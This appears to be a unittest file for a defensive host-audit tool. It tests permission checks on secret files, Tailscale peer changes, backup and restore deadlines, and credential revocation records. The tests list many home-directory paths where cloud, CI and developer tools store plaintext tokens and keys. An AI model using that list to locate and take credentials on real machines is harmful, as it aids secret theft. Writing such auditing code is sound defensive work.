        # 既定候補に無く、開いた権限でも素通りしていた
        with tempfile.TemporaryDirectory() as tmp:
            rels = [os.path.join(".config", "age", "keys.txt"),
                    os.path.join(".config", "sops", "age",
                                 "keys.txt"),
                    os.path.join(".pulumi", "credentials.json"),
                    os.path.join(".config", "glab-cli",
                                 "config.yml"),
                    os.path.join(".composer", "auth.json")]
            for rel in rels:
                path = os.path.join(tmp, rel)
                os.makedirs(os.path.dirname(path), exist_ok=True)
                self.make(path, 0o644)
            for root, _dirs, _files in os.walk(tmp):
                os.chmod(root, 0o755)
            findings = orina_patrol.check_secret_permissions(
                home=tmp)
            self.assertEqual(
                {f.subject for f in findings},
                {"secret:age-keys", "secret:sops-age-keys",
                 "secret:pulumi-credentials",
                 "secret:glab-config", "secret:composer-auth"})
            for rel in rels:
                os.chmod(os.path.join(tmp, rel), 0o600)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=tmp),
                [])

    def test_deploy_platform_cli_tokens_are_targets(self):
        # Wrangler・Vercel・Netlify・Supabase・Railwayの
        # 平文トークンは既定候補に無く、開いた権限でも
        # 素通りしていた
        with tempfile.TemporaryDirectory() as tmp:
            rels = [os.path.join(".wrangler", "config",
                                 "default.toml"),
                    os.path.join(".local", "share",
                                 "com.vercel.cli", "auth.json"),
                    os.path.join(".config", "netlify",
                                 "config.json"),
                    os.path.join(".supabase", "access-token"),
                    os.path.join(".railway", "config.json")]
            for rel in rels:
                path = os.path.join(tmp, rel)
                os.makedirs(os.path.dirname(path), exist_ok=True)
                self.make(path, 0o644)
            for root, _dirs, _files in os.walk(tmp):
                os.chmod(root, 0o755)
            findings = orina_patrol.check_secret_permissions(
                home=tmp)
            self.assertEqual(
                {f.subject for f in findings},
                {"secret:wrangler-config", "secret:vercel-auth",
                 "secret:netlify-config",
                 "secret:supabase-token",
                 "secret:railway-config"})
            for rel in rels:
                os.chmod(os.path.join(tmp, rel), 0o600)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=tmp),
                [])

    def test_ci_and_build_credential_files_are_targets(self):
        # Sentry・CircleCI・Maven・Gradle・pipの設定は
        # 平文のトークン・パスワードを持ちうるのに既定候補に
        # 無く、開いた権限でも素通りしていた
        with tempfile.TemporaryDirectory() as tmp:
            rels = [".sentryclirc",
                    os.path.join(".circleci", "cli.yml"),
                    os.path.join(".m2", "settings.xml"),
                    os.path.join(".gradle", "gradle.properties"),
                    os.path.join(".config", "pip", "pip.conf")]
            for rel in rels:
                path = os.path.join(tmp, rel)
                os.makedirs(os.path.dirname(path), exist_ok=True)
                self.make(path, 0o644)
            for root, _dirs, _files in os.walk(tmp):
                os.chmod(root, 0o755)
            findings = orina_patrol.check_secret_permissions(
                home=tmp)
            self.assertEqual(
                {f.subject for f in findings},
                {"secret:sentryclirc", "secret:circleci-config",
                 "secret:maven-settings",
                 "secret:gradle-properties",
                 "secret:pip-config"})
            for rel in rels:
                os.chmod(os.path.join(tmp, rel), 0o600)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=tmp),
                [])

    def test_midsize_cloud_cli_credential_files_are_targets(self):
        # Hetzner・Linode・Vultr・Scaleway・AkamaiのCLI設定は
        # 平文のAPIトークン・秘密鍵を持ちうるのに既定候補に
        # 無く、開いた権限でも素通りしていた
        with tempfile.TemporaryDirectory() as tmp:
            rels = [os.path.join(".config", "hcloud", "cli.toml"),
                    os.path.join(".config", "linode-cli"),
                    ".vultr-cli.yaml",
                    os.path.join(".config", "scw", "config.yaml"),
                    ".edgerc"]
            for rel in rels:
                path = os.path.join(tmp, rel)
                os.makedirs(os.path.dirname(path), exist_ok=True)
                self.make(path, 0o644)
            for root, _dirs, _files in os.walk(tmp):
                os.chmod(root, 0o755)
            findings = orina_patrol.check_secret_permissions(
                home=tmp)
            self.assertEqual(
                {f.subject for f in findings},
                {"secret:hcloud-config",
                 "secret:linode-cli-config",
                 "secret:vultr-cli-config",
                 "secret:scw-config",
                 "secret:edgerc"})
            for rel in rels:
                os.chmod(os.path.join(tmp, rel), 0o600)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=tmp),
                [])

    def test_data_and_payment_cli_credential_files_are_targets(self):
        # Databricks・Snowflake・dbt・Stripe・Terraformの設定は
        # 平文のPAT・DBパスワード・APIキーを直接持つのに既定
        # 候補に無く、開いた権限でも素通りしていた
        with tempfile.TemporaryDirectory() as tmp:
            rels = [".databrickscfg",
                    os.path.join(".snowflake", "config.toml"),
                    os.path.join(".config", "snowflake",
                                 "connections.toml"),
                    os.path.join(".dbt", "profiles.yml"),
                    os.path.join(".config", "stripe", "config.toml"),
                    ".terraformrc"]
            for rel in rels:
                path = os.path.join(tmp, rel)
                os.makedirs(os.path.dirname(path), exist_ok=True)
                self.make(path, 0o644)
            for root, _dirs, _files in os.walk(tmp):
                os.chmod(root, 0o755)
            findings = orina_patrol.check_secret_permissions(
                home=tmp)
            self.assertEqual(
                {f.subject for f in findings},
                {"secret:databrickscfg",
                 "secret:snowflake-config",
                 "secret:snowflake-connections",
                 "secret:dbt-profiles",
                 "secret:stripe-config",
                 "secret:terraformrc"})
            for rel in rels:
                os.chmod(os.path.join(tmp, rel), 0o600)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=tmp),
                [])

    def test_writable_ancestor_dir_is_boundary(self):
        # ファイル600でも祖先が777なら他者が差し替え・削除
        # できるのに所見0件だった
        with tempfile.TemporaryDirectory() as tmp:
            gh = os.path.join(tmp, ".config", "gh")
            os.makedirs(gh)
            self.make(os.path.join(gh, "hosts.yml"), 0o600)
            os.chmod(gh, 0o777)
            os.chmod(os.path.join(tmp, ".config"), 0o775)
            os.chmod(tmp, 0o777)
            findings = orina_patrol.check_secret_permissions(
                home=tmp)
            self.assertEqual(len(findings), 1)
            finding = findings[0]
            self.assertEqual(finding.subject, "secret:ancestor-dir")
            self.assertEqual(finding.rule_id,
                             "R-ORINA-SECRET-PERMS")
            self.assertEqual(finding.count, 3)
            self.assertNotIn(tmp, finding.summary)
            self.assertIn(gh, finding.proposal)
            # sticky付きは他者のファイルを消せないので除く。
            # 読み・実行だけ開いた祖先も所見にしない
            os.chmod(gh, 0o1777)
            os.chmod(os.path.join(tmp, ".config"), 0o755)
            os.chmod(tmp, 0o755)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=tmp),
                [])

    def test_symlink_target_writable_ancestor_is_boundary(self):
        # リンク側の置き場所が安全でも、リンク先が書き換え
        # 可能な場所にあれば実体を差し替えられるのに所見0件
        # だった
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            shared = os.path.join(tmp, "shared")
            os.makedirs(home)
            os.makedirs(shared)
            os.chmod(home, 0o755)
            target = self.make(os.path.join(shared, "npmrc"), 0o600)
            os.symlink(target, os.path.join(home, ".npmrc"))
            os.chmod(shared, 0o777)
            findings = orina_patrol.check_secret_permissions(
                home=home)
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0].subject,
                             "secret:ancestor-dir")
            self.assertEqual(findings[0].count, 1)
            self.assertNotIn(tmp, findings[0].summary)
            self.assertIn(shared, findings[0].proposal)
            # リンク先の置き場所を絞れば所見なし
            os.chmod(shared, 0o755)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=home),
                [])

    def test_intermediate_symlink_writable_ancestor_is_boundary(self):
        # ファイル自体はリンクでなくても、途中のディレクトリ
        # (.config/gh) がリンクで実体が書き換え可能な場所に
        # あれば差し替えられるのに所見0件だった
        with tempfile.TemporaryDirectory() as tmp:
            home = os.path.join(tmp, "home")
            shared = os.path.join(tmp, "shared")
            real = os.path.join(shared, "gh")
            os.makedirs(os.path.join(home, ".config"))
            os.makedirs(real)
            for path, mode in ((home, 0o700),
                               (os.path.join(home, ".config"),
                                0o700),
                               (shared, 0o777), (real, 0o700)):
                os.chmod(path, mode)
            self.make(os.path.join(real, "hosts.yml"), 0o600)
            os.symlink(real, os.path.join(home, ".config", "gh"))
            findings = orina_patrol.check_secret_permissions(
                home=home)
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0].subject,
                             "secret:ancestor-dir")
            self.assertEqual(findings[0].count, 1)
            self.assertNotIn(tmp, findings[0].summary)
            self.assertIn(shared, findings[0].proposal)
            # 実体側の置き場所を絞れば所見なし
            os.chmod(shared, 0o755)
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=home),
                [])

    def test_default_acl_inheritance_is_boundary(self):
        # .ssh が700でも既定ACLがあれば新規鍵へ他者の権限が
        # 継承されるのに、モードビットだけでは所見0件だった
        def acl(entries):
            raw = (2).to_bytes(4, "little")
            for tag, perm, ident in entries:
                raw += tag.to_bytes(2, "little")
                raw += perm.to_bytes(2, "little")
                raw += ident.to_bytes(4, "little")
            return raw

        grant = acl([(1, 7, 0xFFFFFFFF), (2, 7, 1001),
                     (4, 0, 0xFFFFFFFF), (16, 7, 0xFFFFFFFF),
                     (32, 0, 0xFFFFFFFF)])
        masked = acl([(1, 7, 0xFFFFFFFF), (2, 7, 1001),
                      (4, 0, 0xFFFFFFFF), (16, 0, 0xFFFFFFFF),
                      (32, 0, 0xFFFFFFFF)])
        with tempfile.TemporaryDirectory() as tmp:
            ssh = os.path.join(tmp, ".ssh")
            os.makedirs(ssh)
            os.chmod(tmp, 0o700)
            os.chmod(ssh, 0o700)
            self.make(os.path.join(ssh, "id_ed25519"), 0o600)

            def only_ssh(path, name):
                self.assertEqual(name, "system.posix_acl_default")
                if path == ssh:
                    return grant
                raise OSError(61, "no data")

            findings = orina_patrol.check_secret_permissions(
                home=tmp, getxattr_fn=only_ssh)
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0].subject, "secret:ssh-dir")
            self.assertIn("既定ACL", findings[0].summary)
            self.assertNotIn(tmp, findings[0].summary)
            self.assertIn("setfacl -k", findings[0].proposal)

            # 祖先 (ホーム) の既定ACLも同じく所見になる
            def only_home(path, name):
                if path == tmp:
                    return grant
                raise OSError(61, "no data")

            findings = orina_patrol.check_secret_permissions(
                home=tmp, getxattr_fn=only_home)
            self.assertEqual(len(findings), 1)
            self.assertEqual(findings[0].subject,
                             "secret:ancestor-dir")

            # mask が0なら実効権限は無く所見にしない。
            # ACL自体が無い場合も所見なし
            def masked_ssh(path, name):
                if path == ssh:
                    return masked
                raise OSError(61, "no data")

            self.assertEqual(
                orina_patrol.check_secret_permissions(
                    home=tmp, getxattr_fn=masked_ssh), [])
            self.assertEqual(
                orina_patrol.check_secret_permissions(home=tmp), [])

    def test_special_bits_owner_and_symlink_target(self):
        with tempfile.TemporaryDirectory() as tmp:
            target = self.make(os.path.join(tmp, "real-key"), 0o644)
            link = os.path.join(tmp, "link-key")
            os.symlink(target, link)
            findings = orina_patrol.check_secret_permissions(
                home=None, extra_paths=[link])
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-SECRET-PERMS"])
            os.chmod(target, 0o4600)
            findings = orina_patrol.check_secret_permissions(
                home=None, extra_paths=[target])
            self.assertEqual(len(findings), 1)
            self.assertIn("特殊ビット", findings[0].summary)
            os.chmod(target, 0o600)
            owner = os.stat(target).st_uid
            findings = orina_patrol.check_secret_permissions(
                home=None, extra_paths=[target],
                euid=owner + 9999)
            own = [f for f in findings
                   if f.subject == "secret:specified"]
            self.assertEqual(len(own), 1)
            self.assertIn("所有者", own[0].summary)
            # 同じ所有者なら所見なし
            self.assertEqual(orina_patrol.check_secret_permissions(
                home=None, extra_paths=[target], euid=owner), [])

    def test_unverifiable_is_unknown_not_safe(self):
        with tempfile.TemporaryDirectory() as tmp:
            dangling = os.path.join(tmp, "dangling")
            os.symlink(os.path.join(tmp, "no-such"), dangling)
            os.makedirs(os.path.join(tmp, ".netrc"))  # ファイル想定にdir
            findings = orina_patrol.check_secret_permissions(
                home=tmp, extra_paths=[dangling])
            self.assertEqual(
                {f.rule_id for f in findings},
                {"R-ORINA-SECRET-UNKNOWN"})
            self.assertEqual(len(findings), 2)
            for finding in findings:
                self.assertEqual(finding.verdict, "boundary")
                self.assertNotIn(tmp, finding.summary)

            def denied(path):
                raise PermissionError("denied")

            findings = orina_patrol.check_secret_permissions(
                home=None, extra_paths=["/whatever"],
                lstat_fn=denied)
            self.assertEqual(findings[0].rule_id,
                             "R-ORINA-SECRET-UNKNOWN")


class TailnetCheckTest(unittest.TestCase):
    def status(self, *ids, backend="Running"):
        return json.dumps({
            "BackendState": backend,
            "Self": {"ID": "self-id"},
            "Peer": {f"nodekey:{i}": {
                "ID": i, "HostName": f"host-{i}",
                "TailscaleIPs": ["100.64.0.1"], "Online": False}
                for i in ids}})

    def run_with(self, text, code=0):
        def run(cmd, timeout=30):
            if cmd == ["tailscale", "status"]:
                # 表示形式の経路も失敗する形 (確認不能のまま)
                return 1, ""
            self.assertEqual(cmd, ["tailscale", "status", "--json"])
            return code, text
        return run

    def test_parse_hashes_only_and_rejects_bad_shape(self):
        hashes = orina_patrol.parse_tailnet_peers(
            self.status("alpha", "beta"))
        self.assertEqual(len(hashes), 2)
        self.assertTrue(all(len(h) == 64 for h in hashes))
        self.assertNotIn("alpha", str(hashes))
        for bad in ("not json", "[]",
                    self.status("alpha", backend="NeedsLogin"),
                    json.dumps({"Peer": {"k": {"HostName": "x"}}}),
                    json.dumps({"Peer": []})):
            self.assertIsNone(orina_patrol.parse_tailnet_peers(bad))

    def test_first_run_records_baseline_hashes_only(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "sub", "tailnet.json")
            findings = orina_patrol.check_tailnet(
                state, run=self.run_with(self.status("alpha")))
            self.assertEqual(findings, [])
            text = open(state, encoding="utf-8").read()
            self.assertNotIn("alpha", text)
            self.assertNotIn("100.64", text)
            self.assertEqual(os.stat(state).st_mode & 0o777, 0o600)
            # オフラインでも一覧に残る端末は消滅ではない
            self.assertEqual(orina_patrol.check_tailnet(
                state, run=self.run_with(self.status("alpha"))), [])

    def test_new_and_gone_persist_until_accepted(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "tailnet.json")
            orina_patrol.check_tailnet(
                state, run=self.run_with(self.status("alpha", "beta")))
            changed = self.run_with(self.status("alpha", "gamma"))
            for _ in range(2):  # 受け入れるまで毎回出る
                findings = orina_patrol.check_tailnet(
                    state, run=changed)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-TAILNET-NEW", "R-ORINA-TAILNET-GONE"])
                self.assertEqual([f.count for f in findings], [1, 1])
                for f in findings:
                    self.assertEqual(f.verdict, "boundary")
                    self.assertNotIn("gamma", f.summary + f.proposal)
            findings = orina_patrol.check_tailnet(
                state, run=changed, accept_changes=True)
            self.assertEqual(len(findings), 2)  # 受け入れ回も報告する
            self.assertEqual(orina_patrol.check_tailnet(
                state, run=changed), [])

    def test_unknown_on_failure_and_corrupt_state_kept(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "tailnet.json")
            findings = orina_patrol.check_tailnet(
                state, run=self.run_with("", code=1))
            self.assertEqual(findings[0].rule_id,
                             "R-ORINA-TAILNET-UNKNOWN")
            self.assertFalse(os.path.exists(state))
            with open(state, "w", encoding="utf-8") as f:
                f.write('{"version": 1, "peer_hashes": ["raw-id"]}')
            findings = orina_patrol.check_tailnet(
                state, run=self.run_with(self.status("alpha")),
                accept_changes=True)
            self.assertEqual(findings[0].rule_id,
                             "R-ORINA-TAILNET-UNKNOWN")
            self.assertIn("raw-id", open(state).read())  # 上書きしない


class BackupFreshnessTest(unittest.TestCase):
    def _record(self, category, days_ago, age):
        tested = orina_patrol._today_date() - datetime.timedelta(
            days=days_ago)
        return {"tested_on": tested.isoformat(),
                "category": category,
                "generation_age_hours": 5 if age is None else age,
                "last_success_age_hours": age, "result": "pass",
                "duration_seconds": 60, "checked_count": 3,
                "mismatch_count": 0, "failure_stage": "none",
                "next_action": "none"}

    def _write(self, tmp, records):
        path = os.path.join(tmp, "restore-record.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump({"schema_version": 1, "records": records}, f)
        return path

    def test_stale_over_24h_latest_per_category_only(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = self._write(tmp, [
                self._record("work_data", 0, 25),
                self._record("ledger_config", 0, 24),
                # 古い stale は最新の新しい記録で置き換わる
                self._record("account_recovery", 10, 100),
                self._record("account_recovery", 0, 1),
                # 3日前・経過1時間は下限でも24時間超が確定する
                self._record("revocation_inventory", 3, 1),
            ])
            before = pathlib.Path(path).read_bytes()
            findings = orina_patrol.check_backup_freshness(path)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-BACKUP-STALE"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertIn("記録上", findings[0].summary)
            self.assertIn("work_data", findings[0].summary)
            self.assertNotIn("account_recovery",
                             findings[0].summary)
            self.assertIn("承認後", findings[0].proposal)
            self.assertEqual(pathlib.Path(path).read_bytes(), before)

    def test_boundary_not_confirmed_and_fresh_no_finding(self):
        with tempfile.TemporaryDirectory() as tmp:
            # 昨日・経過24時間は日付だけでは24時間超と確定しない
            path = self._write(tmp, [
                self._record("work_data", 1, 24),
                self._record("ledger_config", 0, 2)])
            self.assertEqual(
                orina_patrol.check_backup_freshness(path), [])

    def test_unknown_placeholder_missing_age_and_unreadable(self):
        with tempfile.TemporaryDirectory() as tmp:
            placeholder = {"tested_on": None,
                           "category": "work_data",
                           "generation_age_hours": None,
                           "last_success_age_hours": None,
                           "result": "unverified",
                           "duration_seconds": None,
                           "checked_count": 0, "mismatch_count": 0,
                           "failure_stage": "precheck",
                           "next_action": "schedule_test"}
            path = self._write(tmp, [placeholder])
            findings = orina_patrol.check_backup_freshness(path)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-BACKUP-UNKNOWN"])

            path = self._write(tmp, [
                self._record("work_data", 0, None)])
            findings = orina_patrol.check_backup_freshness(path)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-BACKUP-UNKNOWN"])
            self.assertIn("work_data", findings[0].summary)

            missing = os.path.join(tmp, "nope.json")
            findings = orina_patrol.check_backup_freshness(missing)
            self.assertEqual(findings[0].rule_id,
                             "R-ORINA-BACKUP-UNKNOWN")
            self.assertNotIn(tmp, findings[0].summary
                             + findings[0].proposal)
            self.assertFalse(os.path.exists(missing))

            with open(path, "w", encoding="utf-8") as f:
                f.write('{"schema_version": 1, "records": '
                        '[{"value": "dummy-secret-value"}]}')
            before = pathlib.Path(path).read_bytes()
            findings = orina_patrol.check_backup_freshness(path)
            self.assertEqual(findings[0].rule_id,
                             "R-ORINA-BACKUP-UNKNOWN")
            self.assertNotIn("dummy-secret-value",
                             findings[0].summary
                             + findings[0].proposal)
            self.assertEqual(pathlib.Path(path).read_bytes(), before)

    def test_cli_patrol_accepts_restore_record(self):
        args = orina_cli.build_parser().parse_args(
            ["patrol", "--restore-record", "restore-record.json"])
        self.assertEqual(args.restore_record, "restore-record.json")


class RestoreDeadlineTest(unittest.TestCase):
    def _record(self, category, days_ago, result="pass"):
        tested = orina_patrol._today_date() - datetime.timedelta(
            days=days_ago)
        row = {"tested_on": tested.isoformat(),
               "category": category,
               "generation_age_hours": 5,
               "last_success_age_hours": 1, "result": result,
               "duration_seconds": 60, "checked_count": 3,
               "mismatch_count": 0, "failure_stage": "none",
               "next_action": "none"}
        if result != "pass":
            row.update({"failure_stage": "restore",
                        "next_action": "schedule_test"})
        return row

    def _write(self, tmp, records):
        path = os.path.join(tmp, "restore-record.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump({"schema_version": 1, "records": records}, f)
        return path

    def test_due_soon_within_7_days_including_today(self):
        with tempfile.TemporaryDirectory() as tmp:
            # 最終合格+92日が期限。今日・7日後は到来、8日後はまだ
            path = self._write(tmp, [
                self._record("work_data", 92),
                self._record("ledger_config", 85),
                self._record("account_recovery", 84),
                self._record("revocation_inventory", 0),
            ])
            before = pathlib.Path(path).read_bytes()
            findings = orina_patrol.check_restore_deadline(path)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-RESTORE-DUE-SOON"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            today = orina_patrol._today_date().isoformat()
            self.assertIn(f"work_data (期限 {today})",
                          findings[0].summary)
            self.assertIn("ledger_config", findings[0].summary)
            self.assertNotIn("account_recovery",
                             findings[0].summary)
            self.assertIn("承認後", findings[0].proposal)
            self.assertEqual(pathlib.Path(path).read_bytes(), before)

    def test_overdue_and_never_passed_fail_does_not_extend(self):
        with tempfile.TemporaryDirectory() as tmp:
            placeholder = {"tested_on": None,
                           "category": "revocation_inventory",
                           "generation_age_hours": None,
                           "last_success_age_hours": None,
                           "result": "unverified",
                           "duration_seconds": None,
                           "checked_count": 0, "mismatch_count": 0,
                           "failure_stage": "precheck",
                           "next_action": "schedule_test"}
            path = self._write(tmp, [
                # 93日前の合格は期限切れ。直近の不合格では延びない
                self._record("work_data", 93),
                self._record("work_data", 0, result="fail"),
                # 古い合格は直近の合格で置き換わる
                self._record("ledger_config", 200),
                self._record("ledger_config", 0),
                self._record("account_recovery", 0,
                             result="unverified"),
                placeholder,
            ])
            findings = orina_patrol.check_restore_deadline(path)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-RESTORE-OVERDUE"])
            self.assertEqual(findings[0].count, 3)
            self.assertIn("期限切れ: work_data",
                          findings[0].summary)
            self.assertIn("合格記録なし: account_recovery, "
                          "revocation_inventory",
                          findings[0].summary)
            self.assertNotIn("ledger_config", findings[0].summary)

    def test_all_in_deadline_quiet_and_as_of_validated(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = self._write(tmp, [
                self._record(category, 10)
                for category in ("account_recovery", "work_data",
                                 "ledger_config",
                                 "revocation_inventory")])
            self.assertEqual(
                orina_patrol.check_restore_deadline(path), [])
            with self.assertRaises(ValueError):
                orina_patrol.check_restore_deadline(
                    path, as_of="2026-12-11")

    def test_unreadable_unknown_without_leak_and_patrol_dedupes(self):
        with tempfile.TemporaryDirectory() as tmp:
            missing = os.path.join(tmp, "nope.json")
            findings = orina_patrol.check_restore_deadline(missing)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-RESTORE-UNKNOWN"])
            self.assertNotIn(tmp, findings[0].summary
                             + findings[0].proposal)
            self.assertFalse(os.path.exists(missing))

            path = os.path.join(tmp, "restore-record.json")
            with open(path, "w", encoding="utf-8") as f:
                f.write('{"schema_version": 1, "records": '
                        '[{"value": "dummy-secret-value"}]}')
            before = pathlib.Path(path).read_bytes()
            findings = orina_patrol.check_restore_deadline(path)
            self.assertEqual(findings[0].rule_id,
                             "R-ORINA-RESTORE-UNKNOWN")
            self.assertNotIn("dummy-secret-value",
                             findings[0].summary
                             + findings[0].proposal)
            self.assertEqual(pathlib.Path(path).read_bytes(), before)

            # 巡回では読めない記録の確認不能を鮮度と期限で
            # 二重に出さない
            quiet = mock.Mock(return_value=[])
            with mock.patch.multiple(
                    orina_patrol, check_listening=quiet,
                    check_local_sshd=quiet,
                    check_apt_updates=quiet, check_ledger=quiet,
                    check_baseline=quiet):
                result = orina_patrol.patrol(
                    ledger_path=os.path.join(tmp, "ledger.jsonl"),
                    baseline_path=os.path.join(tmp, "base.json"),
                    check_secrets=False,
                    restore_record_path=missing, record=False)
            self.assertEqual(
                [f.rule_id for f in result["findings"]],
                ["R-ORINA-BACKUP-UNKNOWN"])


class RevocationInventoryAgeTest(unittest.TestCase):
    def _entry(self, entry_id, kind, days_ago, status="active"):
        reviewed = None
        if days_ago is not None:
            reviewed = (orina_patrol._today_date()
                        - datetime.timedelta(days=days_ago)
                        ).isoformat()
        return {"entry_id": entry_id, "kind": kind,
                "purpose": "mail", "scope": "single_service",
                "revoke_step": "revoke_token", "priority": 1,
                "status": status, "last_reviewed": reviewed,
                "depends_on": []}

    def _write(self, tmp, entries):
        path = os.path.join(tmp, "revocation.json")
        with open(path, "w", encoding="utf-8") as f:
            json.dump({"schema_version": 1, "entries": entries}, f)
        return path

    def test_stale_over_90_days_revoked_excluded(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = self._write(tmp, [
                self._entry("old-token", "api_token", 91),
                self._entry("old-key", "ssh_key", 200,
                            status="unknown"),
                # ちょうど90日と新しい確認は古いと言わない
                self._entry("edge", "password", 90),
                self._entry("fresh", "session", 1),
                # 失効済みは確認が古くても問わない
                self._entry("gone", "mfa", 500, status="revoked"),
            ])
            before = pathlib.Path(path).read_bytes()
            findings = orina_patrol.check_revocation_inventory(path)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-REVOCATION-STALE"])
            self.assertEqual(findings[0].count, 2)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertIn("api_token 1件", findings[0].summary)
            self.assertIn("ssh_key 1件", findings[0].summary)
            # entry_id は所見へ残さない
            self.assertNotIn("old-token", findings[0].summary
                             + findings[0].proposal)
            self.assertIn("承認後", findings[0].proposal)
            self.assertEqual(pathlib.Path(path).read_bytes(), before)

    def test_unreviewed_future_empty_and_all_revoked(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = self._write(tmp, [
                self._entry("never", "api_token", None),
                self._entry("future", "ssh_key", -1),
                self._entry("fresh", "session", 0),
            ])
            findings = orina_patrol.check_revocation_inventory(path)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-REVOCATION-UNKNOWN"])
            self.assertEqual(findings[0].count, 2)

            path = self._write(tmp, [])
            findings = orina_patrol.check_revocation_inventory(path)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-REVOCATION-UNKNOWN"])

            path = self._write(tmp, [
                self._entry("gone", "mfa", None, status="revoked")])
            self.assertEqual(
                orina_patrol.check_revocation_inventory(path), [])

    def test_unreadable_and_secret_like_do_not_leak(self):
        with tempfile.TemporaryDirectory() as tmp:
            missing = os.path.join(tmp, "nope.json")
            findings = orina_patrol.check_revocation_inventory(
                missing)
            self.assertEqual(findings[0].rule_id,
                             "R-ORINA-REVOCATION-UNKNOWN")
            self.assertNotIn(tmp, findings[0].summary
                             + findings[0].proposal)
            self.assertFalse(os.path.exists(missing))

            path = os.path.join(tmp, "revocation.json")
            with open(path, "w", encoding="utf-8") as f:
                f.write('{"schema_version": 1, "entries": '
                        '[{"value": "dummy-secret-value"}]}')
            before = pathlib.Path(path).read_bytes()
            findings = orina_patrol.check_revocation_inventory(path)
            self.assertEqual(findings[0].rule_id,
                             "R-ORINA-REVOCATION-UNKNOWN")
            self.assertNotIn("dummy-secret-value",
                             findings[0].summary
                             + findings[0].proposal)
            self.assertEqual(pathlib.Path(path).read_bytes(), before)

    def test_cli_patrol_accepts_revocation_inventory(self):
        args = orina_cli.build_parser().parse_args(
            ["patrol", "--revocation-inventory", "revocation.json"])
        self.assertEqual(args.revocation_inventory,
                         "revocation.json")


class PatrolHistorySummaryTest(unittest.TestCase):
    def _row(self, ts, rule, subject, source="orina:patrol"):
        return {"ts": ts, "source": source,
                "action": "orina_patrol_finding", "rule_id": rule,
                "detail": {"count": 1, "subject": subject}}

    def test_latest_previous_diff_and_candidate_classes(self):
        rows = [
            # 前々回・前回・最新回の3巡回 (各1時間空き)
            self._row("2026-12-11T01:00:00+09:00",
                      "R-ORINA-SECRET-PERMS", "secret:aws-dir"),
            self._row("2026-12-11T02:00:00+09:00",
                      "R-ORINA-SECRET-PERMS", "secret:aws-dir"),
            self._row("2026-12-11T02:00:01+09:00",
                      "R-ORINA-SECRET-PERMS", "secret:aws-dir"),
            self._row("2026-12-11T02:00:02+09:00",
                      "R-ORINA-UPDATE-UNKNOWN", "local:apt"),
            self._row("2026-12-11T02:00:03+09:00",
                      "R-ORINA-PUBLIC-PORT", "local:port"),
            self._row("2026-12-11T03:00:00+09:00",
                      "R-ORINA-SECRET-PERMS", "secret:aws-dir"),
            self._row("2026-12-11T03:00:01+09:00",
                      "R-ORINA-SECRET-PERMS", "secret:aws-dir"),
            self._row("2026-12-11T03:00:02+09:00",
                      "R-ORINA-UPDATE-UNKNOWN", "local:apt"),
            self._row("2026-12-11T03:00:03+09:00",
                      "R-ORINA-HOST-OFFLINE", "host:fmv"),
            # 巡回でない行・未知ルール・生の対象値は数えない/写さない
            self._row("2026-12-11T03:00:04+09:00",
                      "R-ORINA-SECRET-PERMS", "secret:aws-dir",
                      source="guardian:ssh"),
            self._row("2026-12-11T03:00:05+09:00",
                      "R-UNKNOWN-RULE", "secret:aws-dir"),
            self._row("2026-12-11T03:00:06+09:00",
                      "R-ORINA-PUBLIC-PORT", "192.0.2.1 user@example"),
        ]
        out = orina_patrol.summarize_patrol_history(rows)
        self.assertEqual(out["runs"], 3)
        self.assertEqual(out["patrol_rows"], 10)
        self.assertEqual(out["latest"]["findings"], 5)
        self.assertEqual(out["latest"]["unique_keys"], 4)
        self.assertEqual(out["latest"]["duplicate_excess"], 1)
        self.assertEqual(out["latest"]["by_verdict"],
                         {"allow": 1, "boundary": 4, "deny": 0})
        self.assertEqual(out["previous"]["findings"], 4)
        self.assertEqual(out["diff"]["findings_delta"], 1)
        self.assertEqual(out["diff"]["new"], [
            "R-ORINA-HOST-OFFLINE|host:fmv",
            "R-ORINA-PUBLIC-PORT|unknown-subject"])
        self.assertEqual(out["diff"]["resolved"],
                         ["R-ORINA-PUBLIC-PORT|local:port"])
        self.assertEqual(out["diff"]["persistent"], [
            "R-ORINA-SECRET-PERMS|secret:aws-dir",
            "R-ORINA-UPDATE-UNKNOWN|local:apt"])
        self.assertEqual(
            out["diff"]["streaks"]["R-ORINA-SECRET-PERMS|secret:aws-dir"],
            3)
        cand = out["false_positive_candidates"]
        self.assertEqual(cand["by_class"], {
            "duplicate-overcount": 1,
            "measurement-unknown": 1,
            "persistent-unchanged": 2,
            "expected-allow": 1})
